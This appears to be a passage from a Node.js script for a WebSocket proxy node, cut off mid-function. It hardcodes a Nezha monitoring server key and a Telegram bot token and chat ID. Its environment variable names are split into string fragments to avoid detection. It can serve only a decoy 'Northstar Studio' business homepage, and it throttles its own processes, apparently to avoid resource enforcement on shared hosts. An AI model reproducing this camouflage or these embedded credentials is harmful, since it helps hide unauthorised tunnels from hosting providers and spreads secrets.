#!/usr/bin/env node
const C = {
  v01: '11111111-1111-1111-1111-111111111111',
  v02: 'false',
  v06: '',
  v07: '15',
  v08: '300',
  v09: 'false',

  v11: 'ws-node',
  v12: '800',
  v16: 'nezha.933993.xyz:443',
  v17: '',
  v18: '83u7ovHwCfzOpaN48r0w1HAIbhhqVT2N',
  v26: '',
  v27: '',
  v28: '180000',
  v29: '30000',
  v30: '10000',
  v31: '300000',
  v32: '',
  v33: '',
  v34: '8962228750:AAGlYPI5a4FVgx0-gUbB383JirHhkuqbwRE',
  v35: '7575949494',
  v36: 'true',
  v99: ''
}
const http = require('http'),
  fs = require('fs'),
  net = require('net'),
  path = require('path'),
  crypto = require('crypto'),
  { spawn } = require('child_process'),
  https = require('https'),
  { EventEmitter } = require('events'),
  UUID = process.env[['UU', 'ID'].join('')] || C.v01,
  DISABLE_NZ = process.env[['DISA', 'BLE_', 'NZ'].join('')] || C.v02,
  NODE_HOST = process.env[['NOD', 'E_H', 'OST'].join('')] || C.v06,
  CPU_LIMIT = process.env[['CPU', '_LI', 'MIT'].join('')] || C.v07,
  LIMIT_TIME = process.env[['LIMI', 'T_TI', 'ME'].join('')] || C.v08,
  SHOW_LOG = process.env[['SHO', 'W_L', 'OG'].join('')] || C.v09,
  APP_NAME = process.env[['APP', '_NA', 'ME'].join('')] || C.v99,
  NAME = process.env[['NA', 'ME'].join('')] || C.v11,
  WEB_PORT = process.env[['WEB', '_PO', 'RT'].join('')] || C.v26,
  SUB_PATH = process.env[['SUB', '_PA', 'TH'].join('')] || C.v12,
  NEZHA_SERVER = process.env[['NEZH', 'A_SE', 'RVER'].join('')] || C.v16,
  NEZHA_PORT = process.env[['NEZH', 'A_PO', 'RT'].join('')] || C.v17,
  NEZHA_KEY = process.env[['NEZ', 'HA_', 'KEY'].join('')] || C.v18,
  WSPATH = process.env[['WS', 'PA', 'TH'].join('')] || C.v27 || UUID.slice(0, 8),
  IDLE_TIMEOUT_MS = process.env[['IDLE_', 'TIMEO', 'UT_MS'].join('')] || C.v28,
  HEARTBEAT_MS = process.env[['HEAR', 'TBEA', 'T_MS'].join('')] || C.v29,
  TCP_TIMEOUT_MS = process.env[['TCP_T', 'IMEOU', 'T_MS'].join('')] || C.v30,
  DOH_TTL_MS = process.env[['DOH_', 'TTL_', 'MS'].join('')] || C.v31,
  METRICS_TOKEN = process.env[['METRI', 'CS_TO', 'KEN'].join('')] || C.v32,
  SERVICE_HOURS = process.env[['SERVI', 'CE_HO', 'URS'].join('')] || C.v33,
  BOT_TOKEN = process.env[['BOT', '_TO', 'KEN'].join('')] || C.v34,
  CHAT_ID = process.env[['CHA', 'T_I', 'D'].join('')] || C.v35,
  CLEAR_CACHE = process.env[['CLEA', 'R_CA', 'CHE'].join('')] || C.v36,
  _xCfg = (() => {
    try {
      const t = fs.readFileSync(path.join(__dirname, '.x'), 'utf8').replace(/^\uFEFF/, ''),
        e = t.trim()
      if (!e) return {}
      let n = t
      if (!/[\r\n]/.test(e) && !/^[A-Za-z_][A-Za-z0-9_]*=/.test(e) && /^[A-Za-z0-9+/=_-]+$/.test(e))
        try {
          const s = Buffer.from(e.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8')
          ;/^[A-Za-z_][A-Za-z0-9_]*=/m.test(s) && (n = s)
        } catch {}
      const r = {}
      for (const s of n.split(/\r?\n/)) {
        const o = s.trim().match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/)
        if (!o) continue
        let i = o[2].trim()
        ;(i.length >= 2 && ((i[0] === "'" && i.endsWith("'")) || (i[0] === '"' && i.endsWith('"'))) && (i = i.slice(1, -1)),
          (r[o[1].toUpperCase()] = i))
      }
      return r
    } catch {
      return {}
    }
  })(),
  _pick = (t, e) => (!process.env[t] && _xCfg[t] ? _xCfg[t] : e),
  _APP_NAME = _pick(['APP', '_NA', 'ME'].join(''), APP_NAME),
  _appName = String(_APP_NAME || '').trim(),
  _appSrc = String(process.env[['APP', '_NA', 'ME'].join('')] || '').trim()
    ? 'env'
    : String(_xCfg[['APP', '_NA', 'ME'].join('')] || '').trim()
      ? 'x'
      : 'plain'
if (
  (_appName.toLowerCase() === ['se', 'rv', 'er'].join('') && _appSrc === 'plain' && (console.error('ERROR: APP_NAME config error'), process.exit(2)),
  _appName && _appName.toLowerCase() !== ['se', 'rv', 'er'].join(''))
) {
  const t = (s) => {
      const o = String(s || '').trim()
      return /^\d+$/.test(o) && +o >= 1 && +o <= 65535 ? +o : 0
    },
    e = t(process.env.PORT) || t(process.env.SERVER_PORT) || 3e3
  let n = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
  try {
    n = fs.readFileSync(path.join(__dirname, ['inde', 'x.ht', 'ml'].join('')), 'utf8')
  } catch {}
  const r = http.createServer((s, o) => {
    const i = (s.url || '/').split('?')[0]
    i === '/' || i === '/index.html'
      ? (o.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': Buffer.byteLength(n) }),
        o.end(s.method === 'HEAD' ? void 0 : n))
      : (o.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' }),
        o.end('<!doctype html><html lang="en"><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>'))
  })
  ;(r.on('error', (s) => console.error(`[web] server error: ${s.message}`)), r.listen(e, () => console.log(`[web] static server listening on ${e}`)))
  return
}
const _NAME_SET = !!String(process.env[['NA', 'ME'].join('')] || _xCfg[['NA', 'ME'].join('')] || '').trim(),
  _UUID = _pick(['UU', 'ID'].join(''), UUID),
  _DISABLE_NZ = _pick(['DISA', 'BLE_', 'NZ'].join(''), DISABLE_NZ),
  _NODE_HOST = _pick(['NOD', 'E_H', 'OST'].join(''), NODE_HOST),
  _CPU_LIMIT = _pick(['CPU', '_LI', 'MIT'].join(''), CPU_LIMIT),
  _LIMIT_TIME = _pick(['LIMI', 'T_TI', 'ME'].join(''), LIMIT_TIME),
  _NAME = _pick(['NA', 'ME'].join(''), NAME),
  _SUB_PATH = _pick(['SUB', '_PA', 'TH'].join(''), SUB_PATH),
  _NEZHA_SERVER = _pick(['NEZH', 'A_SE', 'RVER'].join(''), NEZHA_SERVER),
  _NEZHA_PORT = _pick(['NEZH', 'A_PO', 'RT'].join(''), NEZHA_PORT),
  _NEZHA_KEY = _pick(['NEZ', 'HA_', 'KEY'].join(''), NEZHA_KEY),
  _WSPATH =
    !process.env[['WS', 'PA', 'TH'].join('')] && !_xCfg[['WS', 'PA', 'TH'].join('')] && WSPATH === UUID.slice(0, 8)
      ? _UUID.slice(0, 8)
      : _pick(['WS', 'PA', 'TH'].join(''), WSPATH),
  _METRICS_TOKEN = _pick(['METRI', 'CS_TO', 'KEN'].join(''), METRICS_TOKEN),
  _SERVICE_HOURS = _pick(['SERVI', 'CE_HO', 'URS'].join(''), SERVICE_HOURS),
  _BOT_TOKEN = _pick(['BOT', '_TO', 'KEN'].join(''), BOT_TOKEN),
  _CHAT_ID = _pick(['CHA', 'T_I', 'D'].join(''), CHAT_ID),
  _validPort = (t) => {
    const e = String(t ?? '').trim(),
      n = /^[0-9]+$/.test(e) ? Number(e) : 0
    return n >= 1 && n <= 65535 ? n : 0
  },
  _PORT = _validPort(_pick(['WEB', '_PO', 'RT'].join(''), WEB_PORT)) || _validPort(process.env.PORT) || _validPort(process.env.SERVER_PORT) || 3e3,
  _IDLE_TIMEOUT_MS = Number(_pick('IDLE_TIMEOUT_MS', IDLE_TIMEOUT_MS)) || 18e4,
  _HEARTBEAT_MS = Number(_pick('HEARTBEAT_MS', HEARTBEAT_MS)) || 3e4,
  _TCP_TIMEOUT_MS = Number(_pick('TCP_TIMEOUT_MS', TCP_TIMEOUT_MS)) || 1e4,
  _DOH_TTL_MS = Number(_pick('DOH_TTL_MS', DOH_TTL_MS)) || 3e5,
  _ENABLE_TLS = (() => {
    const t = String(_NODE_HOST || '')
        .trim()
        .replace(/^\[|\](?::\d+)?$/g, ''),
      e = /^\d+\.\d+\.\d+\.\d+(?::\d+)?$/.test(t) ? t.split(':')[0] : t
    return e !== ['1.2', '.3.', '4'].join('') && net.isIP(e) !== 0
  })(),
  _SHOW_LOG = ['true', '1', 'yes', 'on'].includes(
    String(_pick(['SHO', 'W_L', 'OG'].join(''), SHOW_LOG))
      .trim()
      .toLowerCase()
  ),
  _CLEAR_CACHE = !['false', '0', 'no', 'off'].includes(
    String(_pick(['CLEA', 'R_CA', 'CHE'].join(''), CLEAR_CACHE))
      .trim()
      .toLowerCase()
  )
function _httpRequest(t, e = {}, n = 5) {
  return new Promise((r, s) => {
    let o
    try {
      o = new URL(t)
    } catch (f) {
      return s(f)
    }
    const i = o.protocol === 'https:' ? https : http,
      c = e.body ? Buffer.from(String(e.body)) : null,
      a = { 'User-Agent': 'Mozilla/5.0', ...(e.headers || {}) }
    c && (a['Content-Length'] = c.length)
    const l = i.request(o, { method: e.method || 'GET', headers: a, timeout: e.timeout || 1e4 }, (f) => {
      if (f.statusCode >= 300 && f.statusCode < 400 && f.headers.location && n > 0)
        return (f.resume(), r(_httpRequest(new URL(f.headers.location, o).toString(), e, n - 1)))
      const u = []
      let _ = 0
      const b = e.maxBytes || 64 * 1024 * 1024
      ;(f.on('data', (m) => {
        if (((_ += m.length), _ > b)) {
          l.destroy(new Error('response too large'))
          return
        }
        u.push(m)
      }),
        f.on('end', () => {
          const m = Buffer.concat(u)
          if (f.statusCode < 200 || f.statusCode >= 300) return s(new Error('HTTP ' + f.statusCode))
          r(m)
        }),
        f.on('error', s))
    })
    ;(l.on('timeout', () => l.destroy(new Error('timeout'))), l.on('error', s), c && l.write(c), l.end())
  })
}
async function _httpGetJson(t, e = {}) {
  const n = await _httpRequest(t, e)
  return JSON.parse(n.toString('utf8'))
}
class _Ws extends EventEmitter {
  constructor(e, n) {
    ;(super(),
      (this.socket = e),
      (this.closed = !1),
      (this._buf = Buffer.alloc(0)),
      (this._frags = []),
      (this._fragBytes = 0),
      (this._fragOpcode = 0),
      e.on('data', (r) => this._feed(r)),
      e.on('error', (r) => {
        ;(this.emit('error', r), this._emitClose())
      }),
      e.on('close', () => this._emitClose()),
      e.on('end', () => this._emitClose()),
      n && n.length && this._feed(n))
  }
  _emitClose() {
    this.closed || ((this.closed = !0), this.emit('close'))
  }
  _frame(e, n) {
    const r = n.length
    let s
    return (
      r < 126
        ? (s = Buffer.from([128 | e, r]))
        : r < 65536
          ? ((s = Buffer.alloc(4)), (s[0] = 128 | e), (s[1] = 126), s.writeUInt16BE(r, 2))
          : ((s = Buffer.alloc(10)), (s[0] = 128 | e), (s[1] = 127), s.writeBigUInt64BE(BigInt(r), 2)),
      Buffer.concat([s, n])
    )
  }
  send(e) {
    if (this.closed) return !1
    if (this.socket.writableLength > 16 * 1024 * 1024) return (this.terminate(), !1)
    const n = Buffer.isBuffer(e) ? e : Buffer.from(e)
    try {
      return this.socket.write(this._frame(2, n))
    } catch {
      return (this.terminate(), !1)
    }
  }
  ping() {
    if (!this.closed)
      try {
        this.socket.write(this._frame(9, Buffer.alloc(0)))
      } catch {
        this.terminate()
      }
  }
  close(e = 1e3, n = '') {
    if (this.closed) return
    const r = Buffer.from(String(n).slice(0, 120)),
      s = Buffer.alloc(2 + r.length)
    ;(s.writeUInt16BE(e, 0), r.copy(s, 2))
    try {
      this.socket.write(this._frame(8, s))
    } catch {}
    this.closed = !0
    try {
      this.socket.end()
    } catch {}
    this.emit('close')
  }
  terminate() {
    const e = this.closed
    this.closed = !0
    try {
      this.socket.destroy()
    } catch {}
    e || this.emit('close')
  }
  _feed(e) {
    for (this._buf = this._buf.length ? Buffer.concat([this._buf, e]) : e; ; ) {
      const n = this._buf
      if (n.length < 2) return
      const r = (n[0] & 128) !== 0,
        s = n[0] & 112,
        o = n[0] & 15,
        i = (n[1] & 128) !== 0
      let c = n[1] & 127,
        a = 2
      if (c === 126) {
        if (n.length < a + 2) return
        ;((c = n.readUInt16BE(a)), (a += 2))
      } else if (c === 127) {
        if (n.length < a + 8) return
        const u = n.readBigUInt64BE(a)
        if (((a += 8), u > 1048576n)) return this.terminate()
        c = Number(u)
      }
      if (s || !i || c > 1048576) return this.terminate()
      if (o >= 8 && (!r || c > 125)) return this.terminate()
      if (n.length < a + 4 + c) return
      const l = n.subarray(a, a + 4)
      a += 4
      const f = Buffer.from(n.subarray(a, a + c))
      for (let u = 0; u < f.length; u++) f[u] ^= l[u & 3]
      if (((this._buf = n.subarray(a + c)), o === 8)) {
        this.close(1e3)
        return
      }
      if (o === 9) {
        if (!this.closed)
          try {
            this.socket.write(this._frame(10, f))
          } catch {
            this.terminate()
            return
          }
        continue
      }
      if (o === 10) {
        this.emit('pong')
        continue
      }
      if (o === 0) {
        if (!this._fragOpcode) return this.terminate()
      } else if (o === 1 || o === 2) {
        if (this._fragOpcode) return this.terminate()
        this._fragOpcode = o
      } else return this.terminate()
      if ((this._frags.push(f), (this._fragBytes += f.length), this._fragBytes > 16 * 1024 * 1024)) return this.terminate()
      if (r) {
        const u = this._frags.length === 1 ? this._frags[0] : Buffer.concat(this._frags)
        if (((this._frags = []), (this._fragBytes = 0), (this._fragOpcode = 0), this.emit('message', u), this.closed)) return
      }
    }
  }
}
function _cpuGroup(t) {
  let e = 0
  const n = []
  let r = []
  try {
    r = fs.readdirSync('/proc')
  } catch {
    return [0, n]
  }
  for (const s of r) {
    if (!/^[0-9]+$/.test(s)) continue
    const o = Number(s)
    if (o === process.pid) continue
    let i = ''
    try {
      i = fs.readFileSync('/proc/' + s + '/stat', 'utf8')
    } catch {
      continue
    }
    const c = i.lastIndexOf(')')
    if (c < 0) continue
    const a = i.slice(c + 2).split(' ')
    a.length < 13 || Number(a[2]) !== t || ((e += Number(a[11]) + Number(a[12])), n.push(o))
  }
  return [e, n]
}
function _cpuCont(t) {
  for (const e of _cpuGroup(t)[1])
    try {
      process.kill(e, 'SIGCONT')
    } catch {}
}
function _cpuSleep(t) {
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, t)
}
function _runCpuLimiter() {
  const t = Number(process.env._CPU_PCT),
    e = Number(process.env._CPU_DUR),
    n = Number(process.env._CPU_PGID),
    r = Number(process.env._CPU_PARENT)
  if (!(t > 0) || !(n > 0)) return
  ;(process.on('SIGTERM', () => {
    ;(_cpuCont(n), process.exit(0))
  }),
    process.on('SIGINT', () => {
      ;(_cpuCont(n), process.exit(0))
    }))
  const s = Date.now()
  let o = 0
  for (; (e === 0 || Date.now() - s < e * 1e3) && !(r > 0 && !fs.existsSync('/proc/' + r)); ) {
    const i = Date.now(),
      c = _cpuGroup(n)[0]
    let a = t - o
    a < 2 && (a = 2)
    let l = []
    for (;;) {
      _cpuSleep(100)
      const u = _cpuGroup(n)
      if (((l = u[1]), u[0] - c >= a)) {
        ;((o = u[0] - c - t), o > t && (o = t))
        break
      }
      if (Date.now() - i >= 1e3) {
        o = 0
        break
      }
    }
    const f = 1e3 - (Date.now() - i)
    if (f > 0 && l.length) {
      for (const u of l)
        try {
          process.kill(u, 'SIGSTOP')
        } catch {}
      _cpuSleep(f)
      for (const u of l)
        try {
          process.kill(u, 'SIGCONT')
        } catch {}
    }
  }
  _cpuCont(n)
}
function _startCpuLimiter() {
  process.env._CPU_LIMITER === '1' && (_runCpuLimiter(), process.exit(0))
  const t = String(_CPU_LIMIT).trim()
  if (!/^[0-9]+$/.test(t)) return
  let e = Number(t)
  if (!(e > 0)) return
  e > 100 && (e = 100)
  let n = 300
  const r = String(_LIMIT_TIME).trim()
  ;/^[0-9]+$/.test(r) && (n = Number(r))
  let s = process.pid
  try {
    const o = fs.readFileSync('/proc/self/stat', 'utf8')
    s = Number(o.slice(o.lastIndexOf(')') + 2).split(' ')[2]) || process.pid
  } catch {}
  try {
    spawn(process.execPath, [__filename], {
      env: { ...process.env, _CPU_LIMITER: '1', _CPU_PCT: String(e), _CPU_DUR: String(n), _CPU_PGID: String(s), _CPU_PARENT: String(process.pid) },
      stdio: 'ignore'
    }).unref()
  } catch {}
}
_startCpuLimiter()
let NODE_NAME = _NAME_SET ? _NAME : 'ws-node',
  _nodeNameDone = _NAME_SET
function _geoJson(t) {
  return new Promise((e) => {
    try {
      const r = (t.startsWith('https:') ? require('https') : require('http')).get(
        t,
        { headers: { 'User-Agent': 'Mozilla/5.0' }, timeout: 3e3 },
        (s) => {
          const o = []
          ;(s.on('data', (i) => o.push(i)),
            s.on('end', () => {
              try {
                e(JSON.parse(Buffer.concat(o).toString('utf8')))
              } catch {
                e(null)
              }
            }))
        }
      )
      ;(r.on('timeout', () => {
        ;(r.destroy(), e(null))
      }),
        r.on('error', () => e(null)))
    } catch {
      e(null)
    }
  })
}
async function resolveNodeName() {
  if (_nodeNameDone) return NODE_NAME
  _nodeNameDone = !0
  const t = [
    ['http://ip-api.com/json?fields=countryCode,isp,org', (e) => [e && e.countryCode, e && (e.isp || e.org)]],
    ['https://ipwho.is/', (e) => [e && e.country_code, e && e.connection && (e.connection.isp || e.connection.org)]]
  ]
  for (const [e, n] of t) {
    const r = await _geoJson(e),
      [s, o] = n(r),
      i = String(s || '')
        .trim()
        .toUpperCase(),
      c = String(o || '').replace(/[^A-Za-z0-9]+/g, '')
    if (/^[A-Z]{2}$/.test(i) && c) {
      NODE_NAME = 'ws-' + i + '-' + c
      break
    }
  }
  return NODE_NAME
}
const log = (...t) => {
  _SHOW_LOG && console.log(...t)
}
;(/^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/.test(_UUID) ||
  (console.error('ERROR: UUID invalid'), process.exit(2)),
  (!Number.isInteger(_PORT) || _PORT < 1 || _PORT > 65535) && (console.error('ERROR: _PORT invalid'), process.exit(2)))
function parseServiceHours(t) {
  const e = String(t || '').trim()
  if (!e) return null
  const n = e.match(/^(\d{1,2})(?::(\d{1,2}))?-(\d{1,2})(?::(\d{1,2}))?$/),
    r = n && Number(n[1]) * 60 + Number(n[2] || 0),
    s = n && Number(n[3]) * 60 + Number(n[4] || 0)
  return !n || r >= 1440 || s >= 1440 || r === s
    ? (log(`[warn] SERVICE_HOURS \u65E0\u6548: ${e}\uFF0C\u65F6\u95F4\u95E8\u4E0D\u542F\u7528`), null)
    : { startMin: r, endMin: s, label: e }
}
const SERVICE_WINDOW = parseServiceHours(_SERVICE_HOURS)
function inServiceHours() {
  if (!SERVICE_WINDOW) return !0
  const t = new Date(),
    e = ((t.getUTCHours() + 8) % 24) * 60 + t.getUTCMinutes(),
    { startMin: n, endMin: r } = SERVICE_WINDOW
  return n < r ? e >= n && e < r : e >= n || e < r
}
const uuidHex = _UUID.replace(/-/g, ''),
  DNS_SERVERS = ['dns.google', 'cloudflare-dns.com'],
  BLOCKED = [
    'speedtest.net',
    'fast.com',
    'speedtest.cn',
    'speed.cloudflare.com',
    'speedof.me',
    'testmy.net',
    'bandwidth.place',
    'speed.io',
    'librespeed.org',
    'speedcheck.org'
  ],
  isBlocked = (t) => {
    const e = (t || '').toLowerCase()
    return BLOCKED.some((n) => e === n || e.endsWith('.' + n))
  },
  metrics = {
    wsTotal: 0,
    wsClosed: 0,
    wsIdleClosed: 0,
    wsOutsideHours: 0,
    wsTcpTimeout: 0,
    durationBuckets: { '<1s': 0, '1-10s': 0, '10-60s': 0, '60-300s': 0, '300s+': 0 },
    dohHit: 0,
    dohMiss: 0,
    dohMsTotal: 0,
    dohCalls: 0,
    subTotal: 0
  }
function bucketDuration(t) {
  const e = t / 1e3
  metrics.durationBuckets[e < 1 ? '<1s' : e < 10 ? '1-10s' : e < 60 ? '10-60s' : e < 300 ? '60-300s' : '300s+']++
}
const subCache = new Map()
function _parseHostPort(t) {
  const e = String(t || '')
    .split(',')[0]
    .trim()
    .replace(/^https?:\/\//i, '')
    .split('/')[0]
    .trim()
  if (!e) return { host: '', port: 0 }
  if (e.startsWith('[')) {
    const r = e.indexOf(']')
    if (r > 0) {
      const s = e.slice(r + 1)
      return { host: e.slice(1, r), port: s.startsWith(':') ? _validPort(s.slice(1)) : 0 }
    }
    return { host: e.replace(/^\[|\]$/g, ''), port: 0 }
  }
  const n = e.split(':')
  return n.length === 2 ? { host: n[0], port: _validPort(n[1]) } : { host: e, port: 0 }
}
function _subEndpoint(t, e) {
  const n = _parseHostPort(_NODE_HOST)
  if ((n.host === ['1.2', '.3.', '4'].join('') && ((n.host = ''), (n.port = 0)), e)) {
    if (!n.host) return { domain: ['__h', 'ost', '__'].join(''), port: 443, tls: !0 }
    if (!n.port && !_ENABLE_TLS) return { domain: n.host, port: 443, tls: !0 }
    const c = n.port || _PORT
    return { domain: n.host, port: c, tls: _ENABLE_TLS || c === 443 }
  }
  const r = t || {},
    s = _parseHostPort(r['x-forwarded-host'] || r.host || ''),
    o = n.host || s.host
  if (_ENABLE_TLS) return { domain: o, port: n.port || s.port || _PORT, tls: !0 }
  if (n.port) return { domain: o, port: n.port, tls: n.port === 443 }
  let i = String(r['x-forwarded-proto'] || '')
    .split(',')[0]
    .trim()
    .toLowerCase()
  return (
    !i && r.forwarded && (i = (String(r.forwarded).match(/proto="?([^;,"]+)/i) || [])[1]?.toLowerCase() || ''),
    !i && r['cf-visitor'] && (i = (String(r['cf-visitor']).match(/"scheme"\s*:\s*"([^"]+)"/i) || [])[1]?.toLowerCase() || ''),
    i === 'https'
      ? { domain: o, port: 443, tls: !0 }
      : s.port
        ? { domain: o, port: s.port, tls: !1 }
        : i === 'http'
          ? { domain: o, port: 80, tls: !1 }
          : { domain: o, port: 443, tls: !0 }
  )
}
function _derLen(t) {
  if (t < 128) return Buffer.from([t])
  const e = []
  for (; t > 0; ) (e.unshift(t & 255), (t >>= 8))
  return Buffer.from([128 | e.length, ...e])
}
function _der(t, e) {
  const n = Buffer.isBuffer(e) ? e : Buffer.concat(e)
  return Buffer.concat([Buffer.from([t]), _derLen(n.length), n])
}
const _derSeq = (...t) => _der(48, t),
  _derOid = (t) => _der(6, Buffer.from(t, 'hex'))
function _derInt(t) {
  let e = Buffer.from(t)
  for (; e.length > 1 && e[0] === 0 && !(e[1] & 128); ) e = e.subarray(1)
  return (e[0] & 128 && (e = Buffer.concat([Buffer.from([0]), e])), _der(2, e))
}
function _ipBytes(t) {
  const e = String(t).split('%')[0]
  if (net.isIP(e) === 4) return Buffer.from(e.split('.').map(Number))
  let n = e
  const r = n.match(/(\d+\.\d+\.\d+\.\d+)$/)
  if (r) {
    const l = r[1].split('.').map(Number)
    n = n.slice(0, n.length - r[1].length) + ((l[0] << 8) | l[1]).toString(16) + ':' + ((l[2] << 8) | l[3]).toString(16)
  }
  const s = n.split('::'),
    o = s[0] ? s[0].split(':') : [],
    i = s.length > 1 && s[1] ? s[1].split(':') : [],
    c = s.length > 1 ? [...o, ...Array(8 - o.length - i.length).fill('0'), ...i] : o,
    a = Buffer.alloc(16)
  return (c.forEach((l, f) => a.writeUInt16BE(parseInt(l || '0', 16), f * 2)), a)
}
function _nodeHostIp() {
  const t = String(_NODE_HOST || '').trim()
  let e = t
  if (t.startsWith('[')) {
    const n = t.indexOf(']')
    e = n > 0 ? t.slice(1, n) : t.replace(/^\[|\]$/g, '')
  } else /^\d+\.\d+\.\d+\.\d+(?::\d+)?$/.test(t) && (e = t.split(':')[0])
  return net.isIP(e.split('%')[0]) !== 0 ? e : ''
}
function _genTls() {
  const t = 0xffffffff00000001000000000000000000000000ffffffffffffffffffffffffn,
    e = 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551n,
    n = [0x6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296n, 0x4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5n],
    r = (p, d) => ((p % d) + d) % d,
    s = (p, d) => {
      let [h, g] = [r(p, d), d],
        [x, y] = [1n, 0n]
      for (; g; ) {
        const v = h / g
        ;(([h, g] = [g, h - v * g]), ([x, y] = [y, x - v * y]))
      }
      return r(x, d)
    },
    o = (p, d) => {
      if (!p) return d
      if (!d) return p
      const [h, g] = p,
        [x, y] = d
      if (h === x && r(g + y, t) === 0n) return null
      const v = r(p === d ? (3n * h * h + t - 3n) * s(2n * g, t) : (y - g) * s(x - h, t), t),
        P = r(v * v - h - x, t)
      return [P, r(v * (h - P) - g, t)]
    },
    i = (p, d) => {
      let h = null
      for (; p; ) (p & 1n && (h = o(h, d)), (d = o(d, d)), (p >>= 1n))
      return h
    },
    c = (p) => Buffer.from(p.toString(16).padStart(64, '0'), 'hex'),
    a = (p) => _derInt(c(p)),
    l = (BigInt('0x' + crypto.createHash('sha256').update('ws-node-tls-v1:fixed').digest('hex')) % (e - 1n)) + 1n,
    f = i(l, n),
    u = Buffer.concat([Buffer.from([4]), c(f[0]), c(f[1])]),
    _ = _derSeq(_derOid('2a8648ce3d040302')),
    b = _derSeq(_der(49, [_derSeq(_derOid('550403'), _der(12, Buffer.from('ws-node')))])),
    m = _derSeq(_der(24, Buffer.from('20240101000000Z')), _der(24, Buffer.from('20340101000000Z'))),
    E = _derSeq(_derSeq(_derOid('2a8648ce3d0201'), _derOid('2a8648ce3d030107')), _der(3, Buffer.concat([Buffer.from([0]), u]))),
    w = (p, d, h) => _derSeq(_derOid(p), ...(d ? [_der(1, Buffer.from([255]))] : []), _der(4, h)),
    R = _derSeq(_der(130, Buffer.from('ws-node'))),
    $ = _der(163, [_derSeq(w('551d11', !1, R), w('551d13', !0, _derSeq()), w('551d25', !1, _derSeq(_derOid('2b06010505070301'))))]),
    T = Buffer.from(crypto.createHash('sha256').update('ws-node-tls-serial-v1:fixed').digest().subarray(0, 16))
  ;((T[0] &= 127), T[0] || (T[0] = 1))
  const B = _derSeq(_der(160, [_derInt(Buffer.from([2]))]), _derInt(T), _, b, m, b, E, $),
    O = BigInt('0x' + crypto.createHash('sha256').update(B).digest('hex')),
    A =
      (BigInt(
        '0x' +
          crypto
            .createHash('sha256')
            .update(Buffer.concat([c(l), crypto.createHash('sha256').update(B).digest()]))
            .digest('hex')
      ) %
        (e - 1n)) +
      1n,
    I = i(A, n)[0] % e
  let S = r(s(A, e) * (O + I * l), e)
  S > e - S && (S = e - S)
  const N = _derSeq(B, _, _der(3, Buffer.concat([Buffer.from([0]), _derSeq(a(I), a(S))]))),
    H =
      `-----BEGIN CERTIFICATE-----
` +
      N.toString('base64')
        .replace(
          /(.{64})/g,
          `$1
`
        )
        .replace(/\n$/, '') +
      `
-----END CERTIFICATE-----
`,
    M = _derSeq(_derInt(Buffer.from([1])), _der(4, c(l)), _der(161, [_der(3, Buffer.concat([Buffer.from([0]), u]))])),
    k =
      `-----BEGIN PRIVATE KEY-----
` +
      _derSeq(_derInt(Buffer.from([0])), _derSeq(_derOid('2a8648ce3d0201'), _derOid('2a8648ce3d030107')), _der(4, M))
        .toString('base64')
        .replace(
          /(.{64})/g,
          `$1
`
        )
        .replace(/\n$/, '') +
      `
-----END PRIVATE KEY-----
`
  return { cert: H, key: k, pcs: crypto.createHash('sha256').update(N).digest('hex') }
}
const _tlsMaterial = _ENABLE_TLS ? _genTls() : { cert: '', key: '', pcs: '' },
  _TLS_CERT = _tlsMaterial.cert,
  _TLS_KEY = _tlsMaterial.key,
  _TLS_PCS = _tlsMaterial.pcs
async function buildSubscription(t, e = !1) {
  const { domain: n, port: r, tls: s } = _subEndpoint(t.headers, e)
  if (!n) return ''
